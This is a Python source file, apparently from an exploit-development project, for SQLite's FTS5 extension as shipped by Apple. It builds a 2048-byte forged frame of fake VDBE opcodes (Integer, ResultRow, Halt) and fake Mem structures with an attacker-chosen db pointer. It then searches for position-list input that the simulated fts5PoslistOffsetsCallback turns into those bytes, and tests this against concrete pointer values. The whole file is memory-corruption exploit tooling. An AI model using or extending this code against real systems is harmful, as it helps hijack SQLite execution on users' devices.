#!/usr/bin/env python3
"""model.py - generalized apple-frame model (wave 33).

Adapted from agents/apple-frame/tools/apple_model.py (wave 32).  Same Apple
27.3 geometry (VdbeOp 40 o, Apple opcodes 73/86/72, Mem 64 o, S=2048: P 1024
+ T 1024, apCsr at T[872..895], aVar[0] at T[896..959], aVar[1] at
T[960..1023]) but the forged pointer Mem.db is NO LONGER restricted to
bytes < 0x80: it can be any 8-byte address whose little-endian bytes form
canonical FTS5 output varints (putvarint of deltas in the callback range).

Two new tools:
  * parse_canonical(bs)      : strict canonical varint parse (putvarint
                               round-trip); returns None on non-canonical.
  * tail_stats(db, ncol=None) : parse the fixed 152-byte tail
                               T[872..1023] (apCsr + aVar[0] + aVar[1]) with
                               aVar[0].db = aVar[1].db = db and report the
                               delta range, walk offsets (mn, mx), minimal
                               nCol for a legal walk, delta_need, and
                               whether 1 is in the visited offsets.
Design: design(fake_db, ncol=...) searches (a, v0) and raises ValueError
with the exact reason when no frame exists (e.g. db = 0x1e4154c08 for any
ncol < 25679).
"""
import struct

HOME_HI = 0x05
DROP = bytes([0xFF] * 9)
CYCLE = bytes([HOME_HI]) + DROP      # 10 bytes: w -> w+3 -> w
PAD = 0x02                           # delta 2: w -> w

OP_INTEGER = 73
OP_RESULTROW = 86
OP_HALT = 72
MEM_SIZE = 64
MEM_INT = 0x0004
FAKE_DB = 0x600000000000
NCOL = 160


def putvarint_signed(v):
    """sqlite3Fts5PutVarint(p, (u64)(i64)v)"""
    u = v & 0xFFFFFFFFFFFFFFFF
    if u <= 0x7F:
        return bytes([u])
    if u <= 0x3FFF:
        return bytes([((u >> 7) & 0x7F) | 0x80, u & 0x7F])
    if u & 0xFF00000000000000:
        out = bytearray(9)
        out[8] = u & 0xFF
        u >>= 8
        for i in range(7, -1, -1):
            out[i] = (u & 0x7F) | 0x80
            u >>= 7
        return bytes(out)
    groups = []
    while u:
        groups.append(u & 0x7F)
        u >>= 7
    groups.reverse()
    return bytes([(g | 0x80) for g in groups[:-1]] + [groups[-1]])


def parse_out(S):
    """Decode S as SQLite/FTS5 varints; signed i64 value for each."""
    out = []
    i = 0
    n = len(S)
    while i < n:
        v = S[i]
        if v < 0x80:
            out.append((v, 1))
            i += 1
            continue
        j = i + 1
        val = v & 0x7F
        k = 1
        while j < n and k < 8:
            b = S[j]
            val = (val << 7) | (b & 0x7F)
            j += 1
            k += 1
            if not (b & 0x80):
                break
        else:
            if j < n:
                val = (val << 8) | S[j]
                j += 1
                k = 9
        if k == 9 or val >= (1 << 63):
            val = val - (1 << 64)
        out.append((val, j - i))
        i = j
    return out


def parse_canonical(bs):
    """Strict parse: every varint must be the canonical putvarint_signed(d).
    Returns (list[(d, start, n, raw)], None) or (None, (start, d, raw, expect))."""
    out = []
    i = 0
    while i < len(bs):
        if bs[i] < 0x80:
            d = bs[i]
            n = 1
            raw = bs[i:i + 1]
        else:
            j = i
            val = 0
            k = 0
            while j < len(bs) and k < 8:
                bb = bs[j]
                val = (val << 7) | (bb & 0x7F)
                j += 1
                k += 1
                if not (bb & 0x80):
                    break
            else:
                if j < len(bs):
                    val = (val << 8) | bs[j]
                    j += 1
                    k = 9
            if k == 0 or k == 1:
                return None, (i, None, bs[i:j].hex(), "(truncated)")
            if k == 9 or val >= (1 << 63):
                val -= (1 << 64)
            d = val
            n = j - i
            raw = bs[i:j]
        if putvarint_signed(d) != raw:
            return None, (i, d, raw.hex(), putvarint_signed(d).hex())
        out.append((d, i, n, raw))
        i += n
    return out, None


def slot_bytes(op, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nexec=0, ncycle=0):
    """Apple 27.3 VdbeOp: 40 bytes, fields identical to vanilla."""
    b = bytearray(40)
    b[0] = op & 0xFF
    b[1] = p4type & 0xFF
    struct.pack_into("<H", b, 2, p5 & 0xFFFF)
    struct.pack_into("<i", b, 4, p1)
    struct.pack_into("<i", b, 8, p2)
    struct.pack_into("<i", b, 12, p3)
    struct.pack_into("<Q", b, 16, p4 & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 24, nexec & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 32, ncycle & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def mem_bytes(fake_db=FAKE_DB, segid=1, naive=False, db_bytes=None):
    """Mem 64 bytes (Apple 27.3).  db_bytes overrides the 8 little-endian
    pointer bytes (generalized: any bytes, not only < 0x80)."""
    ptr = db_bytes if db_bytes is not None else fake_db.to_bytes(8, "little")
    assert len(ptr) == 8
    b = bytearray(MEM_SIZE)
    if not naive and segid:
        struct.pack_into("<q", b, 0, segid)
        struct.pack_into("<H", b, 20, MEM_INT)
    b[24:32] = ptr
    return bytes(b)


def tail_bytes(fake_db=FAKE_DB, segid=1, naive=False, db_bytes=None,
               db1=None, db1_bytes=None):
    """C region: apCsr[0..2] = 0 (24) + aVar[0] (64) + aVar[1] (64) = 152.
    db1 / db1_bytes give aVar[1].db its own value (e.g. 0)."""
    p1 = fake_db if db1 is None else db1
    return (bytes(24) + mem_bytes(fake_db, segid, naive, db_bytes)
            + mem_bytes(p1, 0, False, db1_bytes))


def tail_stats(db, segid=1, naive=False, db1=None, db1_bytes=None):
    """Analyze the fixed 152-byte tail for Mem.db = db (8-byte address).
    Returns dict: ok, err, bytes, dmin, dmax, mn, mx (walk offsets relative
    to the start of T[872]), min_ncol (mx-mn+1), delta_need
    (max(0, dmax-1) because max canonical delta = nCol+1), visited_offsets
    (set of offsets w - w_start, includes 0)."""
    tb = tail_bytes(db, segid, naive, None, db1, db1_bytes)
    vs, err = parse_canonical(tb)
    raw = db.to_bytes(8, "little").hex() if isinstance(db, int) else db.hex()
    if vs is None:
        return {"ok": False, "err": err, "bytes": raw}
    w = 0
    offs = []
    for d, _i, _n, _raw in vs:
        w += d - 2
        offs.append(w)
    dmin = min(d for d, _i, _n, _r in vs)
    dmax = max(d for d, _i, _n, _r in vs)
    mn = min(0, min(offs))
    mx = max(0, max(offs))
    return {"ok": True, "err": None, "bytes": raw, "dmin": dmin, "dmax": dmax,
            "mn": mn, "mx": mx, "min_ncol": mx - mn + 1,
            "delta_need": max(0, dmax - 1), "nvar": len(vs),
            "visited_offsets": set([0] + offs)}


def program_slots(p1_val=2, rr_p1=1, rr_p2=1, halt_p1=0, mode="int"):
    if mode == "halt":
        return slot_bytes(OP_HALT, p1=halt_p1, p2=0) + bytes([PAD]) * 80
    return (slot_bytes(OP_INTEGER, p1=p1_val, p2=1)
            + slot_bytes(OP_RESULTROW, p1=rr_p1, p2=rr_p2)
            + slot_bytes(OP_HALT, p1=halt_p1, p2=0))


def walk(S):
    w = 0
    ws = []
    ds = []
    for d, ln in parse_out(S):
        w = w + d - 2
        ws.append(w)
        ds.append((d, ln))
    return w, ws, ds


def build_input(S, C):
    Cset = set(C)
    w = 0
    cur = 0
    inp = bytearray()
    ws = []
    for d, ln in parse_out(S):
        w_new = w + d - 2
        if w_new not in Cset:
            raise ValueError("w_new=%d (d=%d) not in colset" % (w_new, d))
        if d >= 0:
            assert cur == w, (cur, w)
            inp += putvarint_signed(d)
            cur = w_new
        else:
            x = cur
            steps = []
            ok = False
            while x >= w_new - 125:
                if x <= w_new + 2 and x not in Cset:
                    v = w_new + 2 - x
                    if 0 <= v <= 127:
                        steps.append(v)
                        ok = True
                        break
                if x - 2 in Cset and x - 1 in Cset:
                    break
                if x - 2 >= w_new - 125 and x - 2 not in Cset:
                    steps.append(0)
                    x -= 2
                elif x - 1 >= w_new - 125 and x - 1 not in Cset:
                    steps.append(1)
                    x -= 1
                else:
                    break
            if not ok:
                raise ValueError("no descent path from %d to %d" % (cur, w_new))
            for v in steps:
                inp.append(v)
            cur = w_new
        w = w_new
        ws.append(w)
    return bytes(inp), ws


def simulate(poslist, C):
    """Exact Python copy of fts5PoslistOffsetsCallback (3.53.0 = Apple 27.3
    source generation)."""
    Cset = set(C)
    i = 0
    iRead = 0
    iWrite = 0
    out = bytearray()
    n = len(poslist)
    while i < n:
        a = poslist[i]
        if not (a & 0x80):
            v = a
            i += 1
        else:
            b = poslist[i + 1]
            if not (b & 0x80):
                v = ((a & 0x7F) << 7) | b
                i += 2
            else:
                c = poslist[i + 2]
                if not (c & 0x80):
                    v = ((a & 0x7F) << 14) | ((b & 0x7F) << 7) | c
                    i += 3
                else:
                    j = i + 1
                    val = a & 0x7F
                    k = 1
                    while j < n and k < 8:
                        bb = poslist[j]
                        val = (val << 7) | (bb & 0x7F)
                        j += 1
                        k += 1
                        if not (bb & 0x80):
                            break
                    else:
                        if j < n:
                            val = (val << 8) | poslist[j]
                            j += 1
                            k = 9
                    v = (val & 0xFFFFFFFF) & 0x7FFFFFFF
                    i = j
        iVal = v + iRead - 2
        iRead = iVal
        if iVal in Cset:
            out += putvarint_signed(iVal + 2 - iWrite)
            iWrite = iVal
    return bytes(out), iRead, iWrite


def _walk_fixed(bs, w):
    for b in bs:
        if b >= 0x80:
            raise ValueError("multi-byte varint in fixed region")
        w = w + b - 2
    return w


def _try_design(a, v0, A, naive, fake_db, ncol, db1=None, db1_bytes=None):
    T_region = tail_bytes(fake_db, 1, naive, None, db1, db1_bytes)
    jump_p = a + 2
    assert 0 <= jump_p <= 127
    rest = 1024 - 1
    cycles_p = rest // 10
    pad_p = rest - cycles_p * 10
    P = CYCLE * cycles_p + bytes([PAD]) * pad_p + bytes([jump_p])
    assert len(P) == 1024
    a_end = _walk_fixed(A, a)
    st = bytearray()
    x = a_end
    while x > 0:
        if x - 2 >= 0 and x - 2 != 1:
            st.append(0x00)
            x -= 2
        elif x - 1 >= 0 and x - 1 != 1:
            st.append(0x01)
            x -= 1
        else:
            raise ValueError("steer stuck at %d" % x)
    assert x == 0
    jv = putvarint_signed(v0 + 2)
    rest_b = 752 - len(st) - len(jv)
    if rest_b < 0:
        raise ValueError("B too short")
    B = bytes(st) + CYCLE * (rest_b // 10) + bytes([PAD]) * (rest_b % 10) + jv
    assert len(B) == 752
    assert len(T_region) == 152
    T = A + B + T_region
    assert len(T) == 1024
    S = P + T
    assert len(S) == 2048
    w_end, ws, ds = walk(S)
    C = sorted(set(ws))
    if 1 in C or min(ws) < 0 or max(ws) >= ncol:
        raise ValueError("walk out of bounds (min=%d max=%d 1inC=%s ncol=%d)"
                         % (min(ws), max(ws), 1 in C, ncol))
    inp, _ = build_input(S, C)
    out, _, _ = simulate(inp, set(C))
    if out != S:
        raise ValueError("simulate != S")
    n9 = sum(1 for _d, ln in ds if ln == 9)
    return {"S": S, "P": P, "A": A, "B": B, "T": T, "Cb": T_region,
            "C": C, "input": inp, "a": a, "v0": v0, "a_end": a_end,
            "steer": bytes(st), "jump": jv, "w_end": w_end, "ws": ws,
            "ds": ds, "n9": n9, "ncol": ncol, "naive": naive,
            "fake_db": fake_db}


def design(fake_db=FAKE_DB, p1_val=2, rr_p1=1, rr_p2=1, halt_p1=0,
           mode="int", naive=False, ncol=NCOL, a_list=None, v0_list=None,
           db1=None, db1_bytes=None):
    """Build the Apple frame S=2048 for an arbitrary Mem.db pointer.
    Searches a in [0,99] and v0 in the exact feasible interval implied by
    the fixed tail.  Raises ValueError('no feasible frame: ...') else."""
    if mode == "halt":
        A = program_slots(halt_p1=halt_p1, mode="halt")
    else:
        A = program_slots(p1_val, rr_p1, rr_p2, halt_p1, mode="int")
    ts = tail_stats(fake_db, 1, naive, db1, db1_bytes)
    if not ts["ok"]:
        raise ValueError("non-canonical pointer varints: %r" % (ts["err"],))
    if ts["dmax"] > ncol + 1:
        raise ValueError("delta %d > nCol+1=%d" % (ts["dmax"], ncol + 1))
    lo = -ts["mn"]
    hi = ncol - 1 - ts["mx"]
    if lo > hi:
        raise ValueError("tail walk needs nCol>=%d (max offset %d, min %d); "
                         "range for v0 empty at nCol=%d" % (ts["min_ncol"], ts["mx"], ts["mn"], ncol))
    if v0_list is None:
        v0_list = list(range(max(0, lo), min(ncol - 1, hi) + 1))
    if a_list is None:
        a_list = list(range(0, 100))
    last = None
    for a in a_list:
        for v0 in v0_list:
            try:
                d = _try_design(a, v0, A, naive, fake_db, ncol, db1, db1_bytes)
            except (ValueError, AssertionError, IndexError) as e:
                last = e
                continue
            d["mode"] = mode
            return d
    raise ValueError("no feasible frame for db=%#x ncol=%d: %r" % (fake_db, ncol, last))


def report(d):
    S = d["S"]
    w_end, ws, ds = walk(S)
    C = sorted(set(ws))
    n9 = sum(1 for _x, ln in ds if ln == 9)
    print("S len=%d varints=%d (9-byte=%d) walk min=%d max=%d end=%d"
          % (len(S), len(ds), n9, min(ws), max(ws), w_end))
    print("C size=%d max=%d 1 in C=%s nCol=%d" % (len(C), max(C), 1 in C, d["ncol"]))
    print("a=%d v0=%d a_end=%d jump=%s" % (d["a"], d["v0"], d["a_end"], d["jump"].hex()))
    print("input len=%d db=%#x" % (len(d["input"]), d["fake_db"]))


if __name__ == "__main__":
    import sys
    tests = [
        ("fake-160", dict(fake_db=FAKE_DB, ncol=160)),
        ("0x181000000-160", dict(fake_db=0x181000000, ncol=160)),
        ("0x182000000-400", dict(fake_db=0x182000000, ncol=400)),
        ("0x182000000-227", dict(fake_db=0x182000000, ncol=227)),
        ("A0-1993", dict(fake_db=0x1e4154c08, ncol=1993)),
        ("A0-25679", dict(fake_db=0x1e4154c08, ncol=25679)),
    ]
    for tag, kw in tests:
        try:
            d = design(**kw)
            print("==", tag)
            report(d)
        except Exception as e:
            print("==", tag, "FAIL:", e)
